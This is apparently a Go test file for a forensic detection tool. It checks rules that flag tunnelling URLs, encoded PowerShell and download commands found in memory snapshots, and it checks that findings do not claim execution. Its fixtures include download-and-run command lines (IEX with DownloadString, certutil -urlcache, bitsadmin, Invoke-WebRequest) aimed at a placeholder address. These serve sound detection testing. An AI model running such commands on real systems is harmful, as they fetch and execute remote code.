package detect

import (
	"strings"
	"testing"

	"tracefall/internal/model"
)

// Native memory event types are fixed by the shared memory contract. The
// tests spell the strings out rather than importing a constant from the
// package that will emit them, so a silent rename on either side fails here.
const (
	testEvtMemoryImageCoverage   = "memory_image_coverage"
	testEvtMemoryStringIndicator = "memory_string_indicator"
	testEvtMemoryCommandFragment = "memory_command_fragment"
	testEvtMemoryEVTXRecord      = "memory_evtx_record"
	testEvtMemoryPEHeader        = "memory_pe_header"
)

func memoryNativeEvent(id, eventType string, extra map[string]string) model.Event {
	return model.Event{
		ID: id, CaseID: "case", CollectionID: "mem-collection", Host: "HOST-B",
		EventType: eventType, ArtifactType: model.ArtifactMemoryAnalysis,
		Timestamp: mustTime("2026-01-02T03:04:05Z"), Extra: extra,
	}
}

func memoryNativeScannerExtra() map[string]string {
	return map[string]string{
		"timestamp_basis": "memory_snapshot",
		"native_scanner":  "memscan@1",
		"physical_offset": "4096",
	}
}

func withExtra(base map[string]string, kv ...string) map[string]string {
	out := map[string]string{}
	for k, v := range base {
		out[k] = v
	}
	for i := 0; i+1 < len(kv); i += 2 {
		out[kv[i]] = kv[i+1]
	}
	return out
}

func requireNoExecutionClaim(t *testing.T, f model.Finding) {
	t.Helper()
	low := strings.ToLower(f.Description)
	if !strings.Contains(low, "not evidence") {
		t.Errorf("%s description makes no explicit non-claim: %q", f.RuleID, f.Description)
	}
	for _, claim := range []string{"proves that", "confirms execution", "confirmed execution", "was executed by", "indicates execution"} {
		if strings.Contains(low, claim) {
			t.Errorf("%s description asserts more than the snapshot supports (%q): %q", f.RuleID, claim, f.Description)
		}
	}
}

func TestMemoryNativeIOCIndicator_TunnellingURLIsAReviewLead(t *testing.T) {
	ev := memoryNativeEvent("ioc-1", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "url", "indicator", "https://abcd1234.lhr.life/updates/payload.ps1",
		"encoding", "ascii", "occurrences", "3"))
	got := findingsFor("memory-ioc-indicator", []model.Event{ev})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want one review lead: %+v", len(got), got)
	}
	f := got[0]
	if f.Severity != model.SeverityMedium || f.Confidence != model.ConfidenceLow {
		t.Errorf("severity/confidence %s/%s, want medium/low", f.Severity, f.Confidence)
	}
	if len(f.SupportingEvents) != 1 || f.SupportingEvents[0] != "ioc-1" {
		t.Errorf("supporting events %v, want the indicator event", f.SupportingEvents)
	}
	for _, want := range []string{"present in memory at acquisition", "lhr.life", "4096"} {
		if !strings.Contains(f.Description, want) {
			t.Errorf("description lacks %q: %q", want, f.Description)
		}
	}
	requireNoExecutionClaim(t, f)
}

func TestMemoryNativeIOCIndicator_PublicAddressIsALowSeverityLead(t *testing.T) {
	ev := memoryNativeEvent("ioc-ip", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "ip", "indicator", "198.51.100.7", "encoding", "utf16le"))
	got := findingsFor("memory-ioc-indicator", []model.Event{ev})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want one low-severity lead", len(got))
	}
	if got[0].Severity != model.SeverityLow || got[0].Confidence != model.ConfidenceLow {
		t.Errorf("severity/confidence %s/%s, want low/low", got[0].Severity, got[0].Confidence)
	}
	if !strings.Contains(got[0].Description, "RFC1918") && !strings.Contains(got[0].Description, "public") {
		t.Errorf("description does not say why the address qualified: %q", got[0].Description)
	}
	requireNoExecutionClaim(t, got[0])
}

func TestMemoryNativeIOCIndicator_DoesNotFlagRoutineStrings(t *testing.T) {
	cases := map[string]model.Event{
		"private address": memoryNativeEvent("ip-private", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "ip", "indicator", "10.20.30.40")),
		"loopback address": memoryNativeEvent("ip-loopback", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "ip", "indicator", "127.0.0.1")),
		"ordinary hostname": memoryNativeEvent("dom-plain", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "domain", "indicator", "www.example.com")),
		"ordinary url": memoryNativeEvent("url-plain", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "url", "indicator", "https://www.example.com/index.html")),
		"email": memoryNativeEvent("email", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "email", "indicator", "analyst@example.com")),
		"empty indicator": memoryNativeEvent("empty", testEvtMemoryStringIndicator,
			withExtra(memoryNativeScannerExtra(), "kind", "url", "indicator", "")),
	}
	for name, ev := range cases {
		if got := findingsFor("memory-ioc-indicator", []model.Event{ev}); len(got) != 0 {
			t.Errorf("%s must not be a finding, got %+v", name, got)
		}
	}
}

func TestMemoryNativeIOCIndicator_OneFindingPerIndicator(t *testing.T) {
	first := memoryNativeEvent("ioc-a", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "domain", "indicator", "session.ngrok-free.app"))
	second := memoryNativeEvent("ioc-b", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "url", "indicator", "https://session.ngrok-free.app/api"))
	got := findingsFor("memory-ioc-indicator", []model.Event{first, second})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want one per (collection, host, indicator): %+v", len(got), got)
	}
	if len(got[0].SupportingEvents) != 2 {
		t.Errorf("supporting events %v, want both recorded occurrences", got[0].SupportingEvents)
	}
}

func TestMemoryNativeIOCIndicator_IgnoresADenseDomainList(t *testing.T) {
	// A public suffix list (or any dense list of suffixes) contains real
	// tunnelling names as ENTRIES, not as endpoints anything used. The
	// scanner marks such an indicator context_kind=domain_list; the rule
	// must keep the event but produce no lead from it.
	listed := memoryNativeEvent("ioc-list", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "domain", "indicator", "ngrok.io", "context_kind", "domain_list",
		"context", "skierva.no.fujitsu.xihuan.sch.jo.press.cc.ma.us.ngrok.io.dd-dns.de"))
	if got := findingsFor("memory-ioc-indicator", []model.Event{listed}); len(got) != 0 {
		t.Fatalf("an indicator that is an entry in a dense domain list produced a lead: %+v", got)
	}
	// The same name recorded as an ordinary string is still a lead.
	ordinary := memoryNativeEvent("ioc-ordinary", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "domain", "indicator", "session.ngrok.io"))
	if got := findingsFor("memory-ioc-indicator", []model.Event{ordinary}); len(got) != 1 {
		t.Fatalf("an ordinary ngrok hostname must still be a review lead, got %+v", got)
	}
}

func TestMemoryNativeEncodedPowerShell_RequiresDecodedText(t *testing.T) {
	encoded := memoryNativeEvent("ps-enc", testEvtMemoryCommandFragment, withExtra(memoryNativeScannerExtra(),
		"decoded", "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"))
	encoded.CommandLine = `powershell.exe -nop -w hidden -EncodedCommand SQBFAFgA`
	got := findingsFor("memory-encoded-powershell", []model.Event{encoded})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want one encoded-PowerShell lead", len(got))
	}
	f := got[0]
	if f.Severity != model.SeverityMedium || f.Confidence != model.ConfidenceLow {
		t.Errorf("severity/confidence %s/%s, want medium/low", f.Severity, f.Confidence)
	}
	for _, want := range []string{"-EncodedCommand", "DownloadString", "present in memory at acquisition"} {
		if !strings.Contains(f.Description, want) {
			t.Errorf("description lacks %q: %q", want, f.Description)
		}
	}
	requireNoExecutionClaim(t, f)

	withoutDecoded := encoded
	withoutDecoded.ID = "ps-enc-nodecoded"
	withoutDecoded.Extra = memoryNativeScannerExtra()
	if got := findingsFor("memory-encoded-powershell", []model.Event{withoutDecoded}); len(got) != 0 {
		t.Errorf("an encoded command with no decoded text must not be a finding: %+v", got)
	}

	notEncoded := encoded
	notEncoded.ID = "ps-plain"
	notEncoded.CommandLine = `powershell.exe -nop -File maintenance.ps1`
	notEncoded.Extra = withExtra(memoryNativeScannerExtra(), "decoded", "Write-Host maintenance")
	if got := findingsFor("memory-encoded-powershell", []model.Event{notEncoded}); len(got) != 0 {
		t.Errorf("a plain script invocation must not be a finding: %+v", got)
	}
}

func TestMemoryNativeDownloadCommand_RecognisesDownloadUtilities(t *testing.T) {
	cases := []struct {
		command  string
		severity string
	}{
		{`certutil.exe -urlcache -split -f http://198.51.100.7/a.exe C:\Windows\Temp\a.exe`, model.SeverityMedium},
		{`bitsadmin /transfer job http://198.51.100.7/a.exe C:\Windows\Temp\a.exe`, model.SeverityMedium},
		{`cmd.exe /c curl.exe -o C:\Windows\Temp\a.exe http://198.51.100.7/a.exe`, model.SeverityLow},
		{`powershell.exe -c "iwr http://198.51.100.7/a.ps1 -OutFile a.ps1"`, model.SeverityMedium},
		{`powershell.exe -c "Invoke-WebRequest http://198.51.100.7/a.ps1"`, model.SeverityMedium},
		{`powershell.exe -c "(New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"`, model.SeverityMedium},
	}
	for _, tc := range cases {
		ev := memoryNativeEvent("dl", testEvtMemoryCommandFragment, memoryNativeScannerExtra())
		ev.CommandLine = tc.command
		got := findingsFor("memory-download-command", []model.Event{ev})
		if len(got) != 1 {
			t.Errorf("%q: got %d findings, want one", tc.command, len(got))
			continue
		}
		if got[0].Severity != tc.severity {
			t.Errorf("%q: severity %s, want %s", tc.command, got[0].Severity, tc.severity)
		}
		if got[0].Confidence != model.ConfidenceLow {
			t.Errorf("%q: confidence %s, want low", tc.command, got[0].Confidence)
		}
		requireNoExecutionClaim(t, got[0])
	}
}

func TestMemoryNativeDownloadCommand_DoesNotFlagOrdinaryCommands(t *testing.T) {
	for _, command := range []string{
		`cmd.exe /c dir C:\Windows\Temp`,
		`certutil -hashfile C:\Windows\Temp\a.exe SHA256`,
		`powershell.exe -nop -File maintenance.ps1`,
		`(curl >= 7.44.0) CURLSSLOPT_NO_PARTIALCHAIN`,
		`Added in cURL 7.21.3. value should be a stream resource`,
		`) | cURL 7.46.0`,
		`random token iwr in plain prose`,
	} {
		ev := memoryNativeEvent("plain", testEvtMemoryCommandFragment, memoryNativeScannerExtra())
		ev.CommandLine = command
		if got := findingsFor("memory-download-command", []model.Event{ev}); len(got) != 0 {
			t.Errorf("%q must not be a finding, got %+v", command, got)
		}
	}
}

func TestMemoryNativeCarvedEVTX_MakesNoFindingOfItsOwn(t *testing.T) {
	record := memoryNativeEvent("carved-1", testEvtMemoryEVTXRecord, withExtra(memoryNativeScannerExtra(),
		"carved_from_memory", "true", "channel", "Security", "record_id", "1187"))
	record.EventID = 4625
	record.Provider = "Microsoft-Windows-Security-Auditing"

	for _, r := range All() {
		if r.ID() == "memory-carved-evtx" {
			if got := r.Evaluate([]model.Event{record}); len(got) != 0 {
				t.Fatalf("memory-carved-evtx must not create findings of its own: %+v", got)
			}
		}
	}
	if got := Run("case", []model.Event{record}); len(got) != 0 {
		t.Fatalf("a carved record on its own must not be promoted into any finding: %+v", got)
	}
}

// A carved record does not need a memory-specific detection rule when the
// scanner also emits it under the normalized type the EVTX parser uses:
// the existing rule reads it unchanged, and the carved provenance stays on
// the event the finding cites. The memory rule above must not shadow it.
func TestMemoryCarvedEVTX_ExistingRuleReadsTheNormalizedRecord(t *testing.T) {
	record := memoryNativeEvent("carved-svc", model.EventServiceInstall, withExtra(memoryNativeScannerExtra(),
		"carved_from_memory", "true", "channel", "System", "record_id", "42", "service_name", "AcmeSvc"))
	record.EventID = 7045
	record.Provider = "Service Control Manager"
	record.FilePath = `C:\Users\Public\svc.exe`

	got := findingsFor("service-persistence", []model.Event{record})
	if len(got) != 1 {
		t.Fatalf("the existing service rule must read the normalized carved record, got %+v", got)
	}
	if got[0].RuleID != "service-persistence" {
		t.Errorf("finding rule %q, want service-persistence (not a memory rule)", got[0].RuleID)
	}
	if len(got[0].SupportingEvents) != 1 || got[0].SupportingEvents[0] != record.ID {
		t.Errorf("supporting events %v, want the carved event", got[0].SupportingEvents)
	}
	for _, f := range Run("case", []model.Event{record}) {
		if strings.HasPrefix(f.RuleID, "memory-") {
			t.Errorf("memory rule %s claimed a normalized carved record; provenance must not become a detection", f.RuleID)
		}
	}
}

func TestMemoryImageIncomplete_StatesTheCoverageLimit(t *testing.T) {
	warning := "image appears incomplete or truncated: only 9.42 GiB of the image contains data"
	ev := memoryNativeEvent("coverage", testEvtMemoryImageCoverage, withExtra(memoryNativeScannerExtra(),
		"coverage_warning", warning))
	got := findingsFor("memory-image-incomplete", []model.Event{ev})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want one coverage-limit observation", len(got))
	}
	f := got[0]
	if f.Severity != model.SeverityLow || f.Confidence != model.ConfidenceHigh {
		t.Errorf("severity/confidence %s/%s, want the informational low/high mapping", f.Severity, f.Confidence)
	}
	for _, want := range []string{warning, "not evidence of absence"} {
		if !strings.Contains(f.Description, want) {
			t.Errorf("description lacks %q: %q", want, f.Description)
		}
	}
	if !strings.Contains(f.Description, "coverage limit") {
		t.Errorf("description must say the finding records the coverage limit, not host activity: %q", f.Description)
	}

	complete := memoryNativeEvent("coverage-ok", testEvtMemoryImageCoverage, memoryNativeScannerExtra())
	if got := findingsFor("memory-image-incomplete", []model.Event{complete}); len(got) != 0 {
		t.Errorf("a coverage event without a warning must not be a finding: %+v", got)
	}
}

// Every native memory finding must say what it cannot show. This covers
// all four producing rules with one fixture set, so a new rule cannot
// quietly omit the caveat.
func TestMemoryNativeFindings_StateWhatTheSnapshotCannotShow(t *testing.T) {
	ioc := memoryNativeEvent("all-ioc", testEvtMemoryStringIndicator, withExtra(memoryNativeScannerExtra(),
		"kind", "domain", "indicator", "abc123.serveo.net"))
	ps := memoryNativeEvent("all-ps", testEvtMemoryCommandFragment, withExtra(memoryNativeScannerExtra(),
		"decoded", "Write-Host hi"))
	ps.CommandLine = `powershell.exe -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA=`
	dl := memoryNativeEvent("all-dl", testEvtMemoryCommandFragment, memoryNativeScannerExtra())
	dl.CommandLine = `certutil -urlcache -f http://198.51.100.7/a.exe a.exe`
	cov := memoryNativeEvent("all-cov", testEvtMemoryImageCoverage, withExtra(memoryNativeScannerExtra(),
		"coverage_warning", "truncated image"))

	findings := Run("case", []model.Event{ioc, ps, dl, cov})
	if len(findings) != 4 {
		t.Fatalf("got %d findings, want one from each native memory rule: %+v", len(findings), findings)
	}
	seen := map[string]bool{}
	for _, f := range findings {
		seen[f.RuleID] = true
		requireNoExecutionClaim(t, f)
		if !strings.Contains(strings.ToLower(f.Description), "memory") {
			t.Errorf("%s does not say the evidence came from memory: %q", f.RuleID, f.Description)
		}
	}
	for _, want := range []string{"memory-ioc-indicator", "memory-encoded-powershell", "memory-download-command", "memory-image-incomplete"} {
		if !seen[want] {
			t.Errorf("rule %s produced no finding in the combined fixture", want)
		}
	}
	for _, r := range All() {
		if r.ID() == "memory-carved-evtx" && seen[r.ID()] {
			t.Errorf("memory-carved-evtx must never appear as a finding")
		}
	}
}
